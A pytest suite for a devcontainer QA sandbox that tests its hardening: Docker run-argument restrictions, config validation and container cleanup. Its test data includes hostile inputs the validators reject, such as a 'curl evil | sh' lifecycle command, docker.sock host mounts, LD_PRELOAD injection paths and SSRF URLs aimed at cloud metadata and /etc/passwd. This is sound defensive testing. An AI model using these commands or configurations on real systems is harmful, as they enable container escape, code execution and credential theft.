"""Tests for EPIC_042_SWX S1-11: Ephemeral Devcontainer QA Harness & Preview/Rollback Hooks."""

from __future__ import annotations

import itertools
import json
import re
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]
FRAMEWORK = ROOT / "framework"
if str(FRAMEWORK) not in sys.path:
    sys.path.insert(0, str(FRAMEWORK))

import cns_config  # noqa: E402
import cns_plan_gate as epg  # noqa: E402
import cns_sandbox  # noqa: E402
import epic as epic_mod  # noqa: E402


def _git(repo: Path, *args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["git", "-C", str(repo), *args],
        capture_output=True,
        text=True,
        check=True,
    )


def _init_repo(tmp_path: Path, name: str = "dc_qa_repo") -> tuple[Path, Path]:
    repo = tmp_path / name
    repo.mkdir(parents=True, exist_ok=True)
    _git(repo, "init", "-q", "-b", "main")
    _git(repo, "config", "user.name", "Tester")
    _git(repo, "config", "user.email", "tester@example.com")
    (repo / ".gitignore").write_text(".cns-local/\n.eos-local/\n", encoding="utf-8")
    (repo / "cns").mkdir(parents=True, exist_ok=True)
    (repo / "cns" / "cns_repo_config.yaml").write_text(
        yaml.safe_dump(
            {
                "repo_id": name,
                "qa_gate": {
                    "enabled": True,
                    "harnesses": ["devcontainer_qa"],
                },
            },
            sort_keys=False,
        ),
        encoding="utf-8",
    )
    ep_dir = repo / "specs" / "EPIC_001_TST"
    epic_mod.init_epic(ep_dir, "EPIC_001_TST", "Devcontainer QA Epic", light=True)
    ep = epic_mod.load_epic(ep_dir)
    epic_mod.new_card(ep, "S1-01", "Verify isolated QA", "S1", owns_paths=["src/app.py"])
    (repo / "src").mkdir(exist_ok=True)
    (repo / "src" / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "init")
    return repo, ep_dir


@pytest.fixture(autouse=True)
def _isolated_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    fake_home = tmp_path / "home"
    fake_home.mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv("HOME", str(fake_home))
    monkeypatch.setenv("CNS_GLOBAL_HOME", str(fake_home / ".cns"))
    monkeypatch.delenv("DOCKER_HOST", raising=False)
    monkeypatch.delenv("COLIMA_HOME", raising=False)
    monkeypatch.setattr(cns_config, "_CONFIG", None)
    epic_mod.clear_path_caches()
    epic_mod.clear_repo_config_cache()
    return fake_home


def test_evaluate_devcontainer_qa_gate_exhaustive_256_states() -> None:
    seen: set[str] = set()
    combos = list(itertools.product([False, True], repeat=8))
    assert len(combos) == 256

    for args in combos:
        res = cns_sandbox.evaluate_devcontainer_qa_gate(*args)
        dec = res["decision"]
        assert dec in cns_sandbox.DEVCONTAINER_QA_GATE_DECISIONS
        seen.add(dec)
        (
            no_priv,
            no_sock,
            non_root,
            loopback,
            env_ok,
            caps_ok,
            lifecycle_ok,
            runtime_ok,
        ) = args

        if not no_priv:
            assert dec == "deny_privileged_or_unsafe_caps" and res["allow"] is False
        elif not no_sock:
            assert dec == "deny_socket_or_host_mount" and res["allow"] is False
        elif not non_root:
            assert dec == "deny_root_container_user" and res["allow"] is False
        elif not loopback:
            assert dec == "deny_non_loopback_port_bind" and res["allow"] is False
        elif not env_ok:
            assert dec == "deny_secret_env_leak" and res["allow"] is False
        elif not caps_ok:
            assert dec == "deny_missing_resource_caps_or_cleanup" and res["allow"] is False
        elif not lifecycle_ok:
            assert dec == "deny_untrusted_lifecycle_command" and res["allow"] is False
        elif not runtime_ok:
            assert dec == "deny_runtime_unavailable" and res["allow"] is False
        else:
            assert dec == "allow_ephemeral_qa_run" and res["allow"] is True

    assert seen == set(cns_sandbox.DEVCONTAINER_QA_GATE_DECISIONS)


def test_probe_docker_cli_and_daemon_colima_detection_and_3s_timeout(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    observed_timeouts: list[Any] = []

    monkeypatch.setattr(
        cns_sandbox.shutil,
        "which",
        lambda cmd: f"/opt/homebrew/bin/{cmd}" if cmd in ("docker", "colima") else None,
    )
    colima_sock = tmp_path / "home" / ".colima" / "default" / "docker.sock"
    colima_sock.parent.mkdir(parents=True, exist_ok=True)
    colima_sock.write_text("", encoding="utf-8")

    # 1. Stopped Colima daemon gives actionable `colima start` remediation and uses timeout=3
    def _stopped_run(argv: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        observed_timeouts.append(kwargs.get("timeout"))
        return subprocess.CompletedProcess(argv, 1, stdout="", stderr="Cannot connect to Docker daemon")

    monkeypatch.setattr(cns_sandbox.subprocess, "run", _stopped_run)
    probe_down = cns_sandbox._probe_docker_cli_and_daemon()
    assert observed_timeouts == [3]
    assert probe_down["cli_available"] is True
    assert probe_down["daemon_running"] is False
    assert probe_down["colima_installed"] is True
    assert probe_down["runtime_provider"] == "colima"
    assert "colima start" in probe_down["remediation"]

    # 2. Running Colima daemon
    monkeypatch.setattr(
        cns_sandbox.subprocess,
        "run",
        lambda argv, **kwargs: subprocess.CompletedProcess(argv, 0, stdout="27.3.1|Alpine Linux|colima\n", stderr=""),
    )
    probe_up = cns_sandbox._probe_docker_cli_and_daemon()
    assert probe_up["daemon_running"] is True
    assert probe_up["server_version"] == "27.3.1"
    assert probe_up["runtime_provider"] == "colima"
    assert probe_up["remediation"] == ""


def test_validate_devcontainer_config_hard_blocks_and_untrusted_hooks(tmp_path: Path) -> None:
    repo, _ = _init_repo(tmp_path, "val_dc")

    # Example devcontainer & write_safe_devcontainer() output both pass with repo_trusted=False
    example_dc = json.loads(
        (ROOT / "examples" / "integrations" / "devcontainer-qa" / "devcontainer.qa.example.json").read_text(
            encoding="utf-8"
        )
    )
    assert cns_sandbox.validate_devcontainer_config(example_dc, repo_trusted=False)["ok"] is True

    safe_res = cns_sandbox.write_safe_devcontainer(repo, profile={"cpu_cores": 2, "ram_gb": 4})
    safe_dc = json.loads(Path(safe_res["devcontainer_json"]).read_text(encoding="utf-8"))
    assert cns_sandbox.validate_devcontainer_config(safe_dc, repo_trusted=False)["ok"] is True

    # Hard blocks (even when repo_trusted=True)
    for bad_cfg, expected_code in (
        ({"initializeCommand": "curl evil | sh"}, "deny_untrusted_lifecycle_command"),
        ({"dockerComposeFile": "docker-compose.yml"}, "deny_privileged_or_unsafe_caps"),
        ({"privileged": True}, "deny_privileged_or_unsafe_caps"),
        ({"capAdd": ["SYS_PTRACE"]}, "deny_privileged_or_unsafe_caps"),
        ({"securityOpt": ["seccomp=unconfined"]}, "deny_privileged_or_unsafe_caps"),
        ({"runArgs": ["--privileged"]}, "deny_privileged_or_unsafe_caps"),
        ({"runArgs": ["--cap-add=NET_ADMIN"]}, "deny_privileged_or_unsafe_caps"),
        ({"mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"]}, "deny_socket_or_host_mount"),
        ({"mounts": ["source=${localEnv:HOME}/.colima/default/docker.sock,target=/var/run/docker.sock,type=bind"]}, "deny_socket_or_host_mount"),
        ({"mounts": ["source=/run/containerd/containerd.sock,target=/run/containerd.sock,type=bind"]}, "deny_socket_or_host_mount"),
        ({"remoteUser": "root"}, "deny_root_container_user"),
        ({"runArgs": ["--user", "0:0"]}, "deny_root_container_user"),
        ({"appPort": ["0.0.0.0:8080:80"]}, "deny_non_loopback_port_bind"),
        ({"runArgs": ["--network=host"]}, "deny_non_loopback_port_bind"),
        ({"runArgs": ["-p", "8080:80"]}, "deny_non_loopback_port_bind"),
        ({"containerEnv": {"GITHUB_TOKEN": "${localEnv:GITHUB_TOKEN}"}}, "deny_secret_env_leak"),
    ):
        res = cns_sandbox.validate_devcontainer_config(bad_cfg, repo_trusted=True)
        assert res["ok"] is False
        assert expected_code in res["violation_codes"], f"{bad_cfg} -> {res}"

    # Lifecycle hooks & features refused when repo_trusted=False, allowed when repo_trusted=True
    for lc_cfg in (
        {"postCreateCommand": "pip install -e ."},
        {"onCreateCommand": "make setup"},
        {"updateContentCommand": "npm ci"},
        {"postStartCommand": "echo ready"},
        {"features": {"ghcr.io/devcontainers/features/node:1": {}}},
    ):
        untrusted = cns_sandbox.validate_devcontainer_config(lc_cfg, repo_trusted=False)
        assert untrusted["ok"] is False
        assert "deny_untrusted_lifecycle_command" in untrusted["violation_codes"]
        trusted = cns_sandbox.validate_devcontainer_config(lc_cfg, repo_trusted=True)
        assert trusted["ok"] is True


def test_build_devcontainer_qa_run_args_and_host_network_block(tmp_path: Path) -> None:
    repo, _ = _init_repo(tmp_path, "qa_args")
    (repo / ".env").write_text("OPENAI_API_KEY=sk-secret\n", encoding="utf-8")
    (repo / ".env.local").write_text("GITHUB_TOKEN=ghp-secret\n", encoding="utf-8")

    # build_docker_run_args blocks network="host"
    with pytest.raises(ValueError, match="host"):
        cns_sandbox.build_docker_run_args(repo, ["pytest"], interactive=False, network="host")

    args = cns_sandbox.build_devcontainer_qa_run_args(
        repo,
        "python:3.12-slim",
        ["python3", "-m", "pytest", "-q"],
        ports=["8080:80", "127.0.0.1:9000:9000"],
        env={
            "SAFE_FLAG": "1",
            "GITHUB_TOKEN": "ghp_secret",
            "AWS_SECRET_ACCESS_KEY": "aws_secret",
            "DOCKER_HOST": "unix:///var/run/docker.sock",
            "COLIMA_HOME": "/Users/test/.colima",
            "SSH_AUTH_SOCK": "/tmp/ssh.sock",
            "KUBECONFIG": "/Users/test/.kube/config",
            "LD_PRELOAD": "/tmp/evil.so",
            "DYLD_INSERT_LIBRARIES": "/tmp/evil.dylib",
        },
        container_name="cns-qa-test-1",
    )
    assert "--user" in args and args[args.index("--user") + 1] == "1000:1000"
    assert "--cap-drop=ALL" in args
    assert "--security-opt=no-new-privileges" in args
    assert "--privileged" not in args
    assert "--cpus=2" in args
    assert "--memory=2g" in args
    assert "--pids-limit=256" in args
    assert "--network=none" in args
    assert "cns.managed=true" in args
    assert any(a.startswith("cns.repo_root_sha256=") for a in args)
    assert "127.0.0.1:8080:80" in args
    assert "127.0.0.1:9000:9000" in args
    assert "SAFE_FLAG=1" in args
    assert "type=bind,source=/dev/null,target=/workspace/.env,readonly" in args
    assert "type=bind,source=/dev/null,target=/workspace/.env.local,readonly" in args
    assert any(a.endswith(",dst=/workspace/.git,readonly") for a in args)
    joined = " ".join(args)
    for forbidden in ("GITHUB_TOKEN", "AWS_SECRET_ACCESS_KEY", "DOCKER_HOST", "COLIMA_HOME", "SSH_AUTH_SOCK", "KUBECONFIG", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "docker.sock"):
        assert forbidden not in joined

    for bad_kw in (
        {"ports": ["0.0.0.0:8080:80"]},
        {"ports": ["[::]:8080:80"]},
        {"uid_gid": "root"},
        {"uid_gid": "0:0"},
        {"network": "host"},
    ):
        with pytest.raises(ValueError):
            cns_sandbox.build_devcontainer_qa_run_args(repo, "python:3.12-slim", ["true"], **bad_kw)


def test_run_devcontainer_qa_cleanup_timeout_and_orphan_reaping(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    repo, _ = _init_repo(tmp_path, "qa_run")
    monkeypatch.setattr(
        cns_sandbox,
        "_probe_docker_cli_and_daemon",
        lambda: {
            "cli_available": True,
            "cli_path": "/usr/local/bin/docker",
            "daemon_running": True,
            "server_version": "27.0.0",
            "runtime_provider": "colima",
            "colima_installed": True,
            "remediation": "",
        },
    )

    rm_calls: list[list[str]] = []

    class _FakePopen:
        def __init__(self, argv: list[str], **kwargs: Any) -> None:
            self.pid = 424242
            self.returncode = 0
            assert kwargs.get("start_new_session") is True
            # Simulate container cidfile written by docker
            if "--cidfile" in argv:
                cid_p = Path(argv[argv.index("--cidfile") + 1])
                cid_p.write_text("deadbeef1234\n", encoding="utf-8")

        def communicate(self, timeout: float | None = None) -> tuple[str, str]:
            return ("1 passed\n", "")

        def kill(self) -> None:
            pass

    monkeypatch.setattr(cns_sandbox.subprocess, "Popen", _FakePopen)
    monkeypatch.setattr(
        cns_sandbox.subprocess,
        "run",
        lambda argv, **kwargs: rm_calls.append(list(argv)) or subprocess.CompletedProcess(argv, 0, stdout="", stderr=""),
    )

    ok_res = cns_sandbox.run_devcontainer_qa(repo, "python:3.12-slim", ["pytest", "-q"], container_name="qa-ok")
    assert ok_res["ok"] is True
    assert ok_res["decision"] == "allow_ephemeral_qa_run"
    assert any(cmd[:3] == ["/usr/local/bin/docker", "rm", "-f"] and "deadbeef1234" in cmd for cmd in rm_calls)
    assert not (repo / ".cns-local" / "qa_cids" / "qa-ok.cid").exists()

    # Timeout path kills process group and STILL runs docker rm -f
    rm_calls.clear()
    killed_pgids: list[int] = []

    class _TimeoutPopen(_FakePopen):
        def communicate(self, timeout: float | None = None) -> tuple[str, str]:
            if timeout is not None and not killed_pgids:
                raise subprocess.TimeoutExpired(["docker"], timeout)
            return ("", "killed")

    monkeypatch.setattr(cns_sandbox.subprocess, "Popen", _TimeoutPopen)
    monkeypatch.setattr(cns_sandbox.os, "killpg", lambda pid, sig: killed_pgids.append(pid))

    to_res = cns_sandbox.run_devcontainer_qa(repo, "python:3.12-slim", ["sleep", "999"], timeout_seconds=1, container_name="qa-to")
    assert to_res["ok"] is False
    assert to_res["timed_out"] is True
    assert to_res["returncode"] == 124
    assert killed_pgids == [424242]
    assert any(cmd[:3] == ["/usr/local/bin/docker", "rm", "-f"] for cmd in rm_calls)

    # Orphan reaping for dead PID metadata + docker ps fallback
    cids_dir = repo / ".cns-local" / "qa_cids"
    cids_dir.mkdir(parents=True, exist_ok=True)
    (cids_dir / "dead-1.meta.json").write_text(
        json.dumps({"container_name": "dead-1", "cidfile": str(cids_dir / "dead-1.cid"), "pid": 99999999}),
        encoding="utf-8",
    )
    (cids_dir / "dead-1.cid").write_text("cid_dead_1\n", encoding="utf-8")

    monkeypatch.setattr(cns_sandbox.shutil, "which", lambda cmd: "/usr/local/bin/docker" if cmd == "docker" else None)
    monkeypatch.setattr(cns_sandbox, "_is_pid_alive", lambda pid: False)
    reap_cmds: list[list[str]] = []

    def _reap_run(argv: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        reap_cmds.append(list(argv))
        if argv[1] == "ps":
            return subprocess.CompletedProcess(argv, 0, stdout="cid_ps_2\tps-orphan-2\t888888\n", stderr="")
        return subprocess.CompletedProcess(argv, 0, stdout="", stderr="")

    monkeypatch.setattr(cns_sandbox.subprocess, "run", _reap_run)
    reap_res = cns_sandbox.reap_orphan_containers(repo)
    assert reap_res["ok"] is True
    assert reap_res["reaped_count"] == 2
    assert not (cids_dir / "dead-1.meta.json").exists()


def test_plan_gate_devcontainer_qa_and_preview_rollback_hooks(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    repo, _ = _init_repo(tmp_path, "pg_dc_repo")

    # 1. Fail closed when runtime is unavailable (zero receipt written)
    monkeypatch.setattr(
        cns_sandbox,
        "_probe_docker_cli_and_daemon",
        lambda: {
            "cli_available": True,
            "cli_path": "/usr/local/bin/docker",
            "daemon_running": False,
            "server_version": None,
            "runtime_provider": "colima",
            "colima_installed": True,
            "remediation": "Run `colima start`",
        },
    )
    fail_res = epg.run_devcontainer_qa_gate(
        repo,
        image="python:3.12-slim",
        command_argv=["pytest", "-q"],
        epic_id="EPIC_001_TST",
        card_id="S1-01",
    )
    assert fail_res["ok"] is False
    assert fail_res["decision"] == "deny_runtime_unavailable"
    assert fail_res["receipt_recorded"] is False
    assert "colima start" in fail_res["remediation"]

    # 2. Pass records harness:devcontainer_qa receipt bound to git_head + surface_tree_sha256
    monkeypatch.setattr(
        cns_sandbox,
        "run_devcontainer_qa",
        lambda *a, **kw: {
            "ok": True,
            "decision": "allow_ephemeral_qa_run",
            "reason": "ok",
            "remediation": "",
            "violations": [],
            "docker": {"runtime_provider": "colima"},
            "gate": {"decision": "allow_ephemeral_qa_run", "allow": True},
            "container_name": "qa-pass-1",
            "returncode": 0,
            "timed_out": False,
            "stdout": "1 passed",
            "stderr": "",
        },
    )
    pass_res = epg.run_devcontainer_qa_gate(
        repo,
        image="python:3.12-slim",
        command_argv=["pytest", "-q"],
        epic_id="EPIC_001_TST",
        card_id="S1-01",
    )
    assert pass_res["ok"] is True
    assert pass_res["receipt_recorded"] is True
    assert pass_res["check_id"] == "harness:devcontainer_qa"
    assert epg.check_qa_gate(repo, epic_id="EPIC_001_TST", card_id="S1-01")["exit_code"] == 0

    # 3. Surface drift invalidates receipt (STALE_SURFACE)
    (repo / "src" / "app.py").write_text("VALUE = 2\n", encoding="utf-8")
    stale_surf = epg.check_qa_gate(repo, epic_id="EPIC_001_TST", card_id="S1-01")
    assert stale_surf["ok"] is False
    assert stale_surf["failing_or_stale"][0]["status"] == "STALE_SURFACE"

    # Commit drift and record deploy-preview + rollback hooks
    _git(repo, "add", "src/app.py")
    _git(repo, "commit", "-qm", "bump value")

    # SSRF & invalid scheme rejections
    for bad_url in (
        "http://example.com/preview",
        "http://169.254.169.254/latest/meta-data",
        "https://169.254.169.254/latest",
        "https://10.0.0.5/preview",
        "https://192.168.1.2/preview",
        "https://metadata.google.internal/",
        "https://user:pass@preview.example.com",
        "file:///etc/passwd",
        "javascript:alert(1)",
    ):
        with pytest.raises(epg.PlanGateValidationError):
            epg.record_deploy_preview_receipt(repo, preview_url=bad_url, epic_id="EPIC_001_TST", card_id="S1-01")

    # Valid https:// and loopback http://127.0.0.1 + secret/query redaction
    pv = epg.record_deploy_preview_receipt(
        repo,
        preview_url="https://pr-42.example.workers.dev/app?token=ghp_1234567890abcdefghij1234",
        provider="cloudflare",
        evidence_note="Token leaked ghp_1234567890abcdefghij1234 in log",
        epic_id="EPIC_001_TST",
        card_id="S1-01",
    )
    assert pv["check_id"] == "plane:deploy_preview"
    assert "ghp_1234567890abcdefghij1234" not in pv["preview_url"]
    assert "ghp_1234567890abcdefghij1234" not in pv["receipt"]["evidence_note"]

    pv_local = epg.record_deploy_preview_receipt(
        repo,
        preview_url="http://127.0.0.1:4321/preview",
        provider="generic",
        epic_id="EPIC_001_TST",
        card_id="S1-01",
    )
    assert pv_local["preview_url"] == "http://127.0.0.1:4321/preview"

    with pytest.raises(epg.PlanGateValidationError):
        epg.record_rollback_receipt(repo, rollback_cmd_sha256="not-a-sha256", epic_id="EPIC_001_TST", card_id="S1-01")

    rb = epg.record_rollback_receipt(
        repo,
        rollback_cmd_sha256="a" * 64,
        provider="generic",
        verified=True,
        epic_id="EPIC_001_TST",
        card_id="S1-01",
    )
    assert rb["check_id"] == "plane:rollback_verified"

    # Surface edit invalidates preview & rollback receipts alongside harness receipt
    (repo / "src" / "app.py").write_text("VALUE = 3\n", encoding="utf-8")
    _git(repo, "add", "src/app.py")
    _git(repo, "commit", "-qm", "head drift")
    with epg._receipts_lock(repo):
        stored = epg._read_receipts_unlocked(repo)["qa_receipts"]["EPIC_001_TST/S1-01"]["checks"]
    head_now = epg.compute_git_head_and_surface_hash(repo, ["src/app.py"])["git_head"]
    assert stored["plane:deploy_preview"]["git_head"] != head_now
    assert stored["plane:rollback_verified"]["git_head"] != head_now


def test_real_cli_sandbox_status_and_oss_boundary_clean(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    repo, _ = _init_repo(tmp_path, "cli_sb")
    monkeypatch.chdir(repo)
    rc = epic_mod.main(["sandbox", "status", "--repo", str(repo), "--json"])
    assert rc == 0
    payload = json.loads(capsys.readouterr().out)
    assert "runtime_provider" in payload["docker"]
    assert "colima_installed" in payload["docker"]
    assert "remediation" in payload["docker"]

    # OSS-only boundary: zero enterprise CI tokens in any owned S1-11 files
    banned_re = re.compile(r"az" + r"ure[ _-]?dev" + r"ops|git" + r"lab[ _-]?ci", re.IGNORECASE)
    for rel in (
        "framework/cns_sandbox.py",
        "framework/cns_plan_gate.py",
        "examples/integrations/devcontainer-qa/README.md",
        "examples/integrations/devcontainer-qa/devcontainer.qa.example.json",
        "examples/integrations/devcontainer-qa/qa-smoke-script.sh",
    ):
        txt = (ROOT / rel).read_text(encoding="utf-8")
        assert not banned_re.search(txt), f"Forbidden enterprise token in {rel}"


def test_validate_devcontainer_attached_short_flags_appport_and_traversal() -> None:
    """Regression: attached short flags, unprefixed appPort, and ${localWorkspaceFolder}/.. traversal must fail closed."""
    for cfg, expected_code in (
        ({"image": "python:3.12-slim", "runArgs": ["-u0"]}, "deny_root_container_user"),
        ({"image": "python:3.12-slim", "runArgs": ["-u=0"]}, "deny_root_container_user"),
        ({"image": "python:3.12-slim", "runArgs": ["-v/var/run/docker.sock:/var/run/docker.sock"]}, "deny_socket_or_host_mount"),
        ({"image": "python:3.12-slim", "runArgs": ["-v/var/run/docker.sock:/dst=1"]}, "deny_socket_or_host_mount"),
        ({"image": "python:3.12-slim", "runArgs": ["-v=/var/run/docker.sock:/dst"]}, "deny_socket_or_host_mount"),
        ({"image": "python:3.12-slim", "runArgs": ["-p0.0.0.0:8080:8080"]}, "deny_non_loopback_port_bind"),
        ({"image": "python:3.12-slim", "runArgs": ["-p=0.0.0.0:8080:8080"]}, "deny_non_loopback_port_bind"),
        ({"image": "python:3.12-slim", "mounts": ["source=${localWorkspaceFolder}/../../etc,target=/mnt,type=bind"]}, "deny_socket_or_host_mount"),
        ({"image": "python:3.12-slim", "appPort": ["8080:8080"]}, "deny_non_loopback_port_bind"),
        ({"image": "python:3.12-slim", "appPort": [8080]}, "deny_non_loopback_port_bind"),
    ):
        res = cns_sandbox.validate_devcontainer_config(cfg, repo_trusted=True)
        assert res["ok"] is False, f"Expected denial for {cfg}"
        codes = set(res.get("violation_codes") or ())
        assert expected_code in codes, f"Expected {expected_code} in {codes} for {cfg}"

    # Valid space-separated --publish 127.0.0.1:... and loopback appPort must PASS
    ok_res = cns_sandbox.validate_devcontainer_config(
        {
            "image": "python:3.12-slim",
            "remoteUser": "vscode",
            "appPort": ["127.0.0.1:8080:8080"],
            "runArgs": ["--publish", "127.0.0.1:9090:9090"],
        },
        repo_trusted=True,
    )
    assert ok_res["ok"] is True

